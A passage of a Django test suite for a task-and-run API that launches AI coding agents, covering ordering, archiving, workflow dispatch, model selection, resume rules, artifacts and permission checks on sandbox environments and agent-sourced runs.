            ("created", "?ordering=-created_at", ["Filed later", "Still running"]),
            ("activity", "?ordering=-last_activity_at", ["Still running", "Filed later"]),
        ]
    )
    def test_list_tasks_ordering(self, _name, query, expected_titles):
        old = self.create_task("Still running")
        Task.objects.filter(id=old.id).update(
            created_at=django_timezone.now() - timedelta(days=3),
            last_activity_at=django_timezone.now(),
        )
        recent = self.create_task("Filed later")
        Task.objects.filter(id=recent.id).update(
            created_at=django_timezone.now() - timedelta(hours=1),
            last_activity_at=django_timezone.now() - timedelta(hours=1),
        )

        response = self.client.get(f"/api/projects/@current/tasks/{query}")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual([task["title"] for task in response.json()["results"]], expected_titles)

    def test_list_tasks_rejects_unknown_ordering(self):
        self.create_task("Task 1")

        response = self.client.get("/api/projects/@current/tasks/?ordering=title")
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

    def test_retrieve_archived_task_still_works(self):
        task = self.create_task("Archived")
        task.archived = True
        task.archived_at = django_timezone.now()
        task.save(update_fields=["archived", "archived_at"])

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        data = response.json()
        self.assertTrue(data["archived"])
        self.assertIsNotNone(data["archived_at"])

    def test_patch_archived_true_stamps_archived_at(self):
        task = self.create_task("Mine")
        self.assertFalse(task.archived)
        self.assertIsNone(task.archived_at)

        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/",
            {"archived": True},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        data = response.json()
        self.assertTrue(data["archived"])
        self.assertIsNotNone(data["archived_at"])

        task.refresh_from_db()
        self.assertTrue(task.archived)
        self.assertIsNotNone(task.archived_at)

    def test_patch_archived_false_clears_archived_at(self):
        task = self.create_task("Mine")
        task.archived = True
        task.archived_at = django_timezone.now()
        task.save(update_fields=["archived", "archived_at"])

        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/",
            {"archived": False},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        data = response.json()
        self.assertFalse(data["archived"])
        self.assertIsNone(data["archived_at"])

        task.refresh_from_db()
        self.assertFalse(task.archived)
        self.assertIsNone(task.archived_at)

    def test_patch_archived_idempotent_preserves_archived_at(self):
        task = self.create_task("Mine")
        original_archived_at = django_timezone.now() - timedelta(days=1)
        task.archived = True
        task.archived_at = original_archived_at
        task.save(update_fields=["archived", "archived_at"])

        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/",
            {"archived": True},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        task.refresh_from_db()
        self.assertTrue(task.archived)
        # archived_at should not be re-stamped because the value did not transition.
        self.assertEqual(task.archived_at, original_archived_at)

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_triggers_workflow(self, mock_workflow):
        task = self.create_task()

        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/run/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()

        self.assertEqual(data["id"], str(task.id))
        self.assertIn("latest_run", data)
        self.assertIsNotNone(data["latest_run"])
        self.assertEqual(data["run"], data["latest_run"])

        latest_run = data["latest_run"]
        run_id = latest_run["id"]

        mock_workflow.assert_called_once_with(
            task_id=str(task.id),
            run_id=run_id,
            team_id=task.team.id,
            user_id=self.user.id,
            posthog_mcp_scopes="full",
        )

        self.assertEqual(latest_run["task"], str(task.id))
        self.assertEqual(latest_run["status"], "queued")
        self.assertEqual(latest_run["environment"], "cloud")

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_starts_pi_task(self, mock_workflow):
        task = self.create_task(runtime=Task.Runtime.PI)

        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/run/")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        run = task.runs.get()
        mock_workflow.assert_called_once()
        workflow_input = mock_workflow.call_args.kwargs
        self.assertEqual(workflow_input["task_id"], str(task.id))
        self.assertEqual(workflow_input["run_id"], str(run.id))
        self.assertEqual(workflow_input["team_id"], task.team.id)
        self.assertEqual(workflow_input["user_id"], self.user.id)
        self.assertEqual(workflow_input["posthog_mcp_scopes"], "full")
        self.assertEqual(workflow_input["initial_message"].message, "Test Description")
        self.assertEqual(workflow_input["initial_message"].artifact_ids, [])
        self.assertNotIn("mode", run.state)
        self.assertNotIn("pending_user_message", run.state)

    @parameterized.expand(
        [
            (
                "explicit_selection",
                ACP_RUN_DEFAULT,
                None,
                {"model": "gpt-5.6-terra", "reasoning_effort": "high"},
                "gpt-5.6-terra",
                "high",
            ),
            ("acp_team_default_is_ignored", ACP_RUN_DEFAULT, None, {}, None, None),
            (
                "pi_team_default_applies",
                {"runtime": "pi", "runtime_adapter": None, "model": "gpt-5.6-terra", "reasoning_effort": "low"},
                None,
                {},
                "gpt-5.6-terra",
                "low",
            ),
            (
                "explicit_effort_survives_acp_team_default",
                ACP_RUN_DEFAULT,
                None,
                {"reasoning_effort": "low"},
                None,
                "low",
            ),
            (
                "resume_carries_the_previous_selection",
                ACP_RUN_DEFAULT,
                {"model": "gpt-5.6-terra", "reasoning_effort": "low"},
                {},
                "gpt-5.6-terra",
                "low",
            ),
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_keeps_pi_model_selection(
        self,
        _name: str,
        team_default: dict[str, str | None],
        previous_state: dict[str, str] | None,
        payload: dict[str, str],
        expected_model: str | None,
        expected_effort: str | None,
        mock_workflow,
    ):
        update_team_ai_run_preferences(self.team.id, **team_default)
        task = self.create_task(runtime=Task.Runtime.PI)
        if previous_state is not None:
            previous = TaskRun.objects.create(
                task=task, team=self.team, status=TaskRun.Status.COMPLETED, state=previous_state
            )
            payload = {**payload, "resume_from_run_id": str(previous.id), "pending_user_message": "Continue"}

        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/run/", payload, format="json")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        run = task.runs.order_by("-created_at").first()
        assert run is not None
        self.assertEqual(
            {key: run.state.get(key) for key in ("model", "reasoning_effort", "runtime_adapter", "provider")},
            {"model": expected_model, "reasoning_effort": expected_effort, "runtime_adapter": None, "provider": None},
        )

    @parameterized.expand(
        [
            ("runtime_adapter", {"runtime_adapter": "codex"}),
            ("initial_permission_mode", {"initial_permission_mode": "plan"}),
            ("model", {"model": "not-a-listed-model"}),
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_rejects_invalid_configuration_for_pi(self, field: str, config: dict[str, str], mock_workflow):
        task = self.create_task(runtime=Task.Runtime.PI)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/", {"model": "gpt-5.6-terra", **config}, format="json"
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(response.json()["attr"], field)
        mock_workflow.assert_not_called()

    @parameterized.expand(
        [
            ("run_source_omitted", None, "full"),
            ("manual", {"run_source": "manual"}, "full"),
            # signal_report implementation runs log their work as report artefacts (task:write tools).
            ("signal_report", {"run_source": "signal_report"}, "full"),
            ("agent", {"run_source": "agent"}, "read_only"),
        ]
    )
    @patch("products.tasks.backend.presentation.views.api._is_internal_debug_team", return_value=True)
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_resolves_mcp_scope_from_run_source(
        self, _name, payload, expected_scope, mock_workflow, _mock_internal_team
    ):
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            payload,
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        self.assertEqual(mock_workflow.call_args.kwargs["posthog_mcp_scopes"], expected_scope)

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_rejects_agent_source_outside_internal_team(self, mock_workflow):
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"run_source": "agent"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        mock_workflow.assert_not_called()

    @parameterized.expand([({},), ({"run_source": "manual"},)])
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    @patch(
        "products.tasks.backend.facade.api.get_task_run_detail", side_effect=AssertionError("Run details not needed")
    )
    def test_run_endpoint_gates_inherited_agent_source(self, payload, _mock_detail, mock_workflow):
        task = self.create_task()
        previous_run = TaskRun.objects.create(
            task=task, team=self.team, status=TaskRun.Status.COMPLETED, state={"run_source": "agent"}
        )
        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {**payload, "resume_from_run_id": str(previous_run.id)},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.assertEqual(task.runs.count(), 1)
        mock_workflow.assert_not_called()

    @parameterized.expand([("run",), ("warm",)])
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_resume_requires_access_to_source_analytics(self, action, mock_workflow):
        task = self.create_task()
        task.origin_product = Task.OriginProduct.SIGNAL_REPORT
        task.save(update_fields=["origin_product"])
        source = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.COMPLETED,
            state={"analytics_query_context": [None], "task_summary": "Protected findings"},
        )
        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/{action}/", {"resume_from_run_id": str(source.id)}, format="json"
        )
        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.assertEqual(task.runs.count(), 1)
        mock_workflow.assert_not_called()

        source.state["analytics_query_context"] = [TASK_ANALYTICS_QUERY]
        source.save(update_fields=["state"])
        allowed = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/{action}/",
            {"resume_from_run_id": str(source.id)},
            format="json",
        )
        self.assertEqual(allowed.status_code, status.HTTP_200_OK)
        if action == "run":
            successor = task.latest_run
            assert successor is not None
            self.assertEqual(successor.state["analytics_query_context"], source.state["analytics_query_context"])
            client = self._sandbox_oauth_client(task.id)
            history = client.get(f"/api/projects/@current/tasks/{task.id}/runs/{source.id}/")
            self.assertEqual(history.status_code, status.HTTP_200_OK)
            self.assertEqual(history.json()["task_summary"], "Protected findings")

    @patch(
        "products.tasks.backend.temporal.client.execute_task_processing_workflow",
        side_effect=RuntimeError("unavailable"),
    )
    def test_run_endpoint_returns_dispatch_error(self, _mock_workflow):
        task = self.create_task()
        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/run/", {}, format="json")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["run_error"], "Failed to start task workflow.")
        self.assertIsNotNone(response.json()["latest_run"])

    @parameterized.expand(
        [(Task.Runtime.ACP, False), (Task.Runtime.ACP, True), (Task.Runtime.PI, False), (Task.Runtime.PI, True)]
    )
    @patch(
        "products.tasks.backend.temporal.client.execute_task_processing_workflow",
        side_effect=AssertionError("Unexpected workflow dispatch"),
    )
    def test_run_endpoint_rejects_scoped_api_resume(
        self, runtime: Task.Runtime, rejected_successor: bool, _dispatch: MagicMock
    ) -> None:
        task = self.create_task(runtime=runtime)
        session = TaskSession.create_for_task(task) if runtime == "pi" else None
        previous = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.COMPLETED,
            github_api_read_access={"repositories": []},
            active_task_session=session,
            state={"github_read_access": True},
        )
        if rejected_successor:
            previous = TaskRun.objects.create(
                task=task,
                team=self.team,
                status=TaskRun.Status.FAILED,
                active_task_session=session,
                state={"resume_from_run_id": str(previous.id)} if runtime == "acp" else {},
            )
        count = task.runs.count()
        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"resume_from_run_id": str(previous.id)},
            format="json",
        )
        assert response.status_code == status.HTTP_400_BAD_REQUEST
        assert response.json()["attr"] == "resume_from_run_id"
        assert "cannot be resumed" in response.json()["detail"]
        assert task.runs.count() == count

    @parameterized.expand(
        [
            ("unscoped", True),
            ("scoped", False),
            ("missing_parent", False),
            ("invalid_parent", False),
            ("cycle", False),
            ("unrelated_scoped", True),
        ]
    )
    def test_github_api_resume_checks_long_histories_with_bounded_queries(self, case: str, allowed: bool) -> None:
        task = self.create_task()
        runs: list[TaskRun] = []
        for index in range(101):
            runs.append(
                TaskRun(
                    task=task,
                    team=self.team,
                    status=TaskRun.Status.COMPLETED,
                    state={"resume_from_run_id": str(runs[-1].id)} if runs else {},
                    github_api_read_access={"repositories": []} if case == "scoped" and index == 0 else None,
                )
            )
        if case in ("missing_parent", "invalid_parent", "cycle"):
            runs[0].state = {
                "resume_from_run_id": {
                    "missing_parent": str(uuid.uuid4()),
                    "invalid_parent": "invalid",
                    "cycle": str(runs[-1].id),
                }[case]
            }
        TaskRun.objects.bulk_create(runs)
        if case == "unrelated_scoped":
            TaskRun.objects.create(task=task, team=self.team, github_api_read_access={"repositories": []})
        with self.assertNumQueries(1):
            assert runs[-1].supports_github_api_resume() is allowed
        if allowed:
            successor = task.create_run(extra_state={"resume_from_run_id": str(runs[-1].id)})
            assert successor.supports_github_api_resume()

    @parameterized.expand([({"pr_base_branch": "main"},), ({"pr_base_branch": None},), ({},)])
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_rejects_different_resume_branch(self, base_state, mock_workflow):
        task = self.create_task()
        previous_run = TaskRun.objects.create(
            task=task, team=self.team, status=TaskRun.Status.COMPLETED, state=base_state
        )
        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"resume_from_run_id": str(previous_run.id), "branch": "other"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(task.runs.count(), 1)
        mock_workflow.assert_not_called()

    @parameterized.expand(
        [
            ("head_branch", {"head_branch": "posthog/work"}, None),
            ("head_branches", {"head_branches": [{"repository": "posthog/posthog", "branch": "posthog/work"}]}, None),
            ("reported_run_branch", {}, "posthog/work"),
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_accepts_resume_branch_the_previous_run_worked_on(
        self, _name, output, stored_branch, mock_workflow
    ):
        task = self.create_task()
        previous_run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.COMPLETED,
            branch=stored_branch,
            output=output,
            state={"pr_base_branch": "main"},
        )

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"resume_from_run_id": str(previous_run.id), "branch": "posthog/work"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        run = task.runs.exclude(id=previous_run.id).get()
        self.assertEqual(run.state["pr_base_branch"], "main")
        self.assertEqual(run.branch, "main")
        mock_workflow.assert_called_once()

    @parameterized.expand([({"pr_base_branch": None}, "release"), ({"pr_base_branch": None}, None), ({}, "release")])
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_resume_ignores_mutable_run_branch(self, base_state, stored_branch, mock_workflow):
        task = self.create_task()
        previous_run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.COMPLETED,
            branch=stored_branch,
            state={"branch": "release", **base_state},
        )
        payload = {"resume_from_run_id": str(previous_run.id)}

        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/run/", payload, format="json")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertNotIn("run_error", response.json())
        run = task.runs.exclude(id=previous_run.id).get()
        self.assertIsNone(run.branch)
        self.assertIsNone(run.state["pr_base_branch"])
        mock_workflow.assert_called_once()

    @parameterized.expand(
        [
            (
                "merge",
                {
                    "state": {
                        "run_source": "manual",
                        "pr_base_branch": "other",
                        "failure_error_type": "ComputeBillingLimitError",
                        "agent_parent_task_id": "00000000-0000-4000-8000-000000000002",
                    }
                },
                True,
            ),
            (
                "remove",
                {
                    "state_remove_keys": [
                        "run_source",
                        "pr_base_branch",
                        "failure_error_type",
                        "agent_parent_task_id",
                        "agent_parent_run_id",
                    ]
                },
                True,
            ),
            (
                "append",
                {
                    "state_append": {
                        "run_source": ["manual"],
                        "pr_base_branch": ["other"],
                        "failure_error_type": ["ComputeBillingLimitError"],
                        "agent_parent_task_id": ["00000000-0000-4000-8000-000000000002"],
                    }
                },
                True,
            ),
            ("empty_list", {"state": []}, False),
            ("default_branch", {"branch": "other", "state": {"branch": "other"}}, True),
        ]
    )
    @patch("products.tasks.backend.models.TaskRun.publish_stream_state_event")
    @patch("products.tasks.backend.presentation.views.api._is_internal_debug_team", return_value=True)
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_sandbox_cannot_change_resume_source_or_branch(
        self, _name, payload, valid, mock_workflow, _mock_internal, _mock_publish
    ):
        task = self.create_task()
        base_branch = None if _name == "default_branch" else "release"
        start_response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"run_source": "agent", **({"branch": base_branch} if base_branch is not None else {})},
            format="json",
        )
        self.assertEqual(start_response.status_code, status.HTTP_200_OK)
        run = task.runs.get()
        self.assertEqual(run.state["pr_base_branch"], base_branch)
        lineage = {
            "agent_parent_task_id": "00000000-0000-4000-8000-000000000001",
            "agent_parent_run_id": "00000000-0000-4000-8000-000000000003",
        }
        run.status = TaskRun.Status.IN_PROGRESS
        run.state = {**run.state, **lineage}
        run.save(update_fields=["status", "state"])
        client = self._sandbox_oauth_client(task.id, internal_scope=True)
        response = client.patch(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/", payload, format="json")

        self.assertEqual(response.status_code, status.HTTP_200_OK if valid else status.HTTP_400_BAD_REQUEST)
        if not valid:
            with self.assertRaisesRegex(ValueError, "Run state must be an object"):
                tasks_facade.update_task_run(
                    run.id, task.id, self.team.id, validated_data=payload, caller_is_agent=True
                )
        run.refresh_from_db()
        self.assertEqual(run.state["run_source"], "agent")
        self.assertEqual(run.state["pr_base_branch"], base_branch)
        self.assertNotIn("failure_error_type", run.state)
        self.assertEqual({key: run.state.get(key) for key in lineage}, lineage)
        run.status = TaskRun.Status.COMPLETED
        run.save(update_fields=["status"])

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/", {"resume_from_run_id": str(run.id)}, format="json"
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        resumed_run = task.runs.exclude(id=run.id).get()
        self.assertEqual(resumed_run.state["run_source"], "agent")
        self.assertEqual(resumed_run.state["pr_base_branch"], base_branch)
        self.assertEqual({key: resumed_run.state.get(key) for key in lineage}, lineage)
        self.assertEqual(resumed_run.branch, base_branch)
        self.assertEqual(mock_workflow.call_args.kwargs["posthog_mcp_scopes"], "read_only")

    @parameterized.expand(
        [
            ({"pending_user_artifact_ids": ["00000000-0000-4000-8000-000000000001"]},),
            ({"runtime": "pi", "initial_permission_mode": "default"},),
            ({"runtime": "pi", "runtime_adapter": "claude", "model": "claude-sonnet-4-6"},),
            ({"sandbox_environment_id": "00000000-0000-4000-8000-000000000001"},),
            ({"custom_image_id": "00000000-0000-4000-8000-000000000001"},),
        ]
    )
    @patch("products.tasks.backend.presentation.views.api._is_internal_debug_team", return_value=True)
    def test_start_run_create_rejects_invalid_inputs_before_creation(self, payload, _mock_internal_team):
        task_count = Task.objects.count()
        response = self.client.post(
            "/api/projects/@current/tasks/",
            {"description": "Do work", "start_run": True, **payload},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(Task.objects.count(), task_count)

    @parameterized.expand(
        [
            (resource, restriction)
            for resource in ("custom_image", "sandbox_environment")
            for restriction in ("private", "other_team", "allowed")
        ]
        + [("custom_image", "not_ready")]
    )
    @patch("products.tasks.backend.presentation.views.api._is_internal_debug_team", return_value=True)
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_start_run_create_checks_resource_access_before_creation(
        self, resource, restriction, mock_workflow, _mock_internal_team
    ):
        resource_team = (
            Team.objects.create(organization=self.organization) if restriction == "other_team" else self.team
        )
        resource_model = SandboxCustomImage if resource == "custom_image" else SandboxEnvironment
        resource_fields = {"team": resource_team, "name": "Run resource", "private": restriction == "private"}
        if resource == "custom_image":
            resource_fields["status"] = (
                SandboxCustomImage.Status.DRAFT if restriction == "not_ready" else SandboxCustomImage.Status.READY
            )
            resource_fields["modal_image_name"] = "posthog-test-image:latest"
        with team_scope(resource_team.id):
            run_resource = resource_model.objects.create(**resource_fields)
        task_count = Task.objects.count()

        response = self.client.post(
            "/api/projects/@current/tasks/",
            {"description": "Resource check", "start_run": True, f"{resource}_id": str(run_resource.id)},
            format="json",
        )

        allowed = restriction == "allowed"
        self.assertEqual(response.status_code, status.HTTP_201_CREATED if allowed else status.HTTP_400_BAD_REQUEST)
        self.assertEqual(Task.objects.count(), task_count + int(allowed))
        if allowed:
            mock_workflow.assert_called_once()
        else:
            mock_workflow.assert_not_called()

    def test_bootstrap_run_rejects_agent_source(self):
        task = self.create_task()
        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/",
            {"environment": "cloud", "run_source": "agent"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertFalse(task.runs.exists())

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_persists_sandbox_environment_id(self, mock_workflow):
        task = self.create_task(created_by=self.user)
        sandbox_environment = SandboxEnvironment.objects.create(
            team=self.team,
            created_by=self.user,
            name="Restricted env",
            network_access_level=SandboxEnvironment.NetworkAccessLevel.CUSTOM,
            allowed_domains=["example.com"],
        )

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"sandbox_environment_id": str(sandbox_environment.id)},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        run_id = response.json()["latest_run"]["id"]
        task_run = TaskRun.objects.get(id=run_id)
        self.assertEqual(task_run.state["sandbox_environment_id"], str(sandbox_environment.id))
        mock_workflow.assert_called_once()

    @parameterized.expand(
        [
            ("run_endpoint", "run", {"sandbox_environment_id": "{sandbox_environment_id}"}),
            (
                "create_run_endpoint",
                "runs",
                {"environment": "cloud", "sandbox_environment_id": "{sandbox_environment_id}"},
            ),
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoints_reject_other_users_private_sandbox_environment(
        self, _name, endpoint, payload_template, mock_workflow
    ):
        other_user = self.create_organization_user("victim")
        task = self.create_task(created_by=self.user)
        sandbox_environment = SandboxEnvironment.objects.create(
            team=self.team,
            created_by=other_user,
            name="Victim's private env",
            private=True,
            environment_variables={"SECRET_KEY": "secret_value"},
        )
        payload = {
            key: str(sandbox_environment.id) if value == "{sandbox_environment_id}" else value
            for key, value in payload_template.items()
        }

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/{endpoint}/",
            payload,
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(response.json()["detail"], "Invalid sandbox_environment_id")
        self.assertFalse(TaskRun.objects.filter(task=task).exists())
        mock_workflow.assert_not_called()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_drops_inaccessible_inherited_sandbox_environment_id(self, mock_workflow):
        other_user = self.create_organization_user("victim")
        task = self.create_task(created_by=self.user)
        sandbox_environment = SandboxEnvironment.objects.create(
            team=self.team,
            created_by=other_user,
            name="Victim's private env",
            private=True,
            environment_variables={"SECRET_KEY": "secret_value"},
        )
        previous_run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.COMPLETED,
            state={"sandbox_environment_id": str(sandbox_environment.id)},
        )

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"resume_from_run_id": str(previous_run.id)},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        run = TaskRun.objects.get(id=response.json()["latest_run"]["id"])
        self.assertEqual(run.state["resume_from_run_id"], str(previous_run.id))
        self.assertNotIn("sandbox_environment_id", run.state)
        mock_workflow.assert_called_once()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_starts_on_the_model_the_message_asks_for(self, _mock_workflow):
        task = self.create_task()
        task.origin_product = Task.OriginProduct.POSTHOG_AI
        task.save(update_fields=["origin_product"])
        completion = MagicMock()
        completion.choices = [
            MagicMock(message=MagicMock(content='{"model": "claude-opus-4-8", "reasoning_effort": null}'))
        ]
        lookup = "products.tasks.backend.logic.services.prompt_model_switch"
        with (
            patch(
                "products.tasks.backend.logic.services.model_catalogue.list_gateway_models",
                return_value=(
                    GatewayModel(
                        id="claude-opus-4-8", owned_by="anthropic", context_window=200_000, family="claude-opus"
                    ),
                    GatewayModel(id="gpt-5.5", owned_by="openai", context_window=400_000, family="gpt"),
                ),
            ),
            patch(f"{lookup}.prompt_model_switch_enabled", return_value=True),
            patch("products.tasks.backend.logic.model_override.build_ai_gateway_openai_client") as build,
        ):
            build.return_value.with_options.return_value.chat.completions.create.return_value = completion
            response = self.client.post(
                f"/api/projects/@current/tasks/{task.id}/run/",
                {"pending_user_message": "use opus for this", "runtime_adapter": "codex", "model": "gpt-5.5"},
                format="json",
            )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        state = TaskRun.objects.get(id=response.json()["latest_run"]["id"]).state
        self.assertEqual((state["runtime_adapter"], state["model"]), ("claude", "claude-opus-4-8"))

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_persists_pending_user_message(self, mock_workflow):
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"pending_user_message": "Read the attached file first"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        run_id = response.json()["latest_run"]["id"]
        task_run = TaskRun.objects.get(id=run_id)
        self.assertEqual(
            task_run.state["pending_user_message"],
            "Read the attached file first",
        )
        mock_workflow.assert_called_once()

    @parameterized.expand(
        [
            ("with_message", {"pending_user_message": "Keep going"}, TaskClientProvenance.POSTHOG_DESKTOP),
            ("without_message", {}, TaskClient.SLACK),
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_records_last_client_only_for_a_prompt(
        self, _name: str, body: dict, expected: TaskClient | TaskClientProvenance, _mock_workflow
    ) -> None:
        task = self.create_task()
        Task.objects.filter(id=task.id).update(last_client=TaskClient.SLACK)

        response = self._oauth_client(ARRAY_APP_CLIENT_ID_DEV).post(
            f"/api/projects/@current/tasks/{task.id}/run/", body, format="json"
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        task.refresh_from_db()
        self.assertEqual(task.last_client, expected)
        self.assertEqual(response.json()["last_client"], expected)

    @patch("posthog.storage.object_storage.copy")
    @patch("posthog.storage.object_storage.tag")
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_attaches_staged_artifacts(self, mock_workflow, mock_tag, mock_copy):
        task = self.create_task()
        staged_artifact = build_task_artifact_entry(
            artifact_id="artifact-123",
            name="spec.pdf",
            artifact_type="user_attachment",
            source="user_attachment",
            size=4096,
            content_type="application/pdf",
            storage_path=f"tasks/artifacts/team_{self.team.id}/task_{task.id}/staged/artifact-123/spec.pdf",
        )
        cache_task_staged_artifact(task, staged_artifact)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {
                "pending_user_message": "Read the file first",
                "pending_user_artifact_ids": ["artifact-123"],
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        run_id = response.json()["latest_run"]["id"]
        task_run = TaskRun.objects.get(id=run_id)
        self.assertEqual(task_run.state["pending_user_message"], "Read the file first")
        self.assertEqual(task_run.state["pending_user_artifact_ids"], ["artifact-123"])
        self.assertEqual(len(task_run.artifacts), 1)
        artifact = task_run.artifacts[0]
        self.assertEqual(artifact["id"], "artifact-123")
        self.assertEqual(artifact["name"], "spec.pdf")
        self.assertEqual(artifact["type"], "user_attachment")
        self.assertEqual(artifact["source"], "user_attachment")
        self.assertEqual(artifact["storage_path"], staged_artifact["storage_path"])
        mock_copy.assert_not_called()
        mock_tag.assert_called_once_with(
            staged_artifact["storage_path"],
            {
                "ttl_days": RUN_ARTIFACT_TTL_DAYS,
                "team_id": str(self.team.id),
            },
        )
        remaining_staged_artifacts, missing_artifact_ids = get_task_staged_artifacts(task, ["artifact-123"])
        self.assertEqual(remaining_staged_artifacts, [])
        self.assertEqual(missing_artifact_ids, ["artifact-123"])
        mock_workflow.assert_called_once()

    @patch("posthog.storage.object_storage.copy")
    @patch("posthog.storage.object_storage.tag")
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_ignores_copy_failures_for_staged_artifacts(self, mock_workflow, mock_tag, mock_copy):
        mock_copy.side_effect = AssertionError("copy should not be called")
        task = self.create_task()
        staged_artifact = build_task_artifact_entry(
            artifact_id="artifact-123",
            name="spec.pdf",
            artifact_type="user_attachment",
            source="user_attachment",
            size=4096,
            content_type="application/pdf",
            storage_path=f"tasks/artifacts/team_{self.team.id}/task_{task.id}/staged/artifact-123/spec.pdf",
        )
        cache_task_staged_artifact(task, staged_artifact)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {
                "pending_user_message": "Read the file first",
                "pending_user_artifact_ids": ["artifact-123"],
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(TaskRun.objects.filter(task=task).count(), 1)
        task_run = TaskRun.objects.get(task=task)
        self.assertEqual(task_run.artifacts, [staged_artifact])
        remaining_staged_artifacts, missing_artifact_ids = get_task_staged_artifacts(task, ["artifact-123"])
        self.assertEqual(remaining_staged_artifacts, [])
